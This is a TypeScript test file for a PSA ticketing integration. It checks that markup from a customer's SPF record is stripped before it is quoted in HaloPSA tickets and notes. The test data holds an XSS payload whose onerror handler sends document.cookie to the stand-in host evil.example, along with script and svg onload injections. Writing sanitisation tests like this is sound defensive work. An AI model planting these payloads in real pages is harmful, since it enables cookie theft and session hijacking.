// rev-sec: text taken from a customer's DNS must never carry markup into a PSA ticket (HaloPSA renders details and notes as HTML).
import { test } from "node:test";
import assert from "node:assert/strict";
import { buildDraft, fixedNote, regressedNote } from "../src/psa/content.ts";
import { EMPTY_MAPPING, type PsaEvent } from "../src/psa/types.ts";

const HOSTILE = 'v=spf1 <img src=x onerror=fetch("//evil.example/"+document.cookie)> <script>alert(1)</script> -all';
const mapping = { ...structuredClone(EMPTY_MAPPING), domains: { "*": { companyId: "1", boardId: "2" } } };
const ev = (type: string): PsaEvent => ({ id: "evt_1", type, api_version: "1", account_id: "acc_A", domain: { id: "dom_1", name: "client.com.au" },
  data: { finding_id: "fnd_dom_1_spf", check: "spf", severity: "high", detail: "SPF has terms receivers cannot read: " + HOSTILE, episodes: 2, proof: { detail: HOSTILE, at: "2026-12-01T00:00:00Z" } } });

test("a hostile SPF record quoted in a finding carries no angle bracket into the ticket body", () => {
  const d = buildDraft(ev("finding.opened"), mapping)!;
  assert.ok(d, "a draft is built");
  assert.doesNotMatch(d.body, /[<>]/);
  assert.match(d.body, /What we saw: SPF has terms receivers cannot read/);   // the useful text survives
  assert.match(d.body, /v=spf1/);
});
test("fixed and regressed notes carry no angle bracket either", () => {
  assert.doesNotMatch(fixedNote(ev("finding.fixed")), /[<>]/);
  assert.doesNotMatch(regressedNote(ev("finding.regressed")), /[<>]/);
});
test("the check name and proof url fields are cleaned the same way", () => {
  const e = ev("finding.opened"); e.data.check = "<b>spf</b>"; e.data.proof_url = "https://titanos.tech/x?a=<svg onload=1>";
  const d = buildDraft(e, mapping)!;
  assert.doesNotMatch(d.body + d.title, /[<>]/);
});
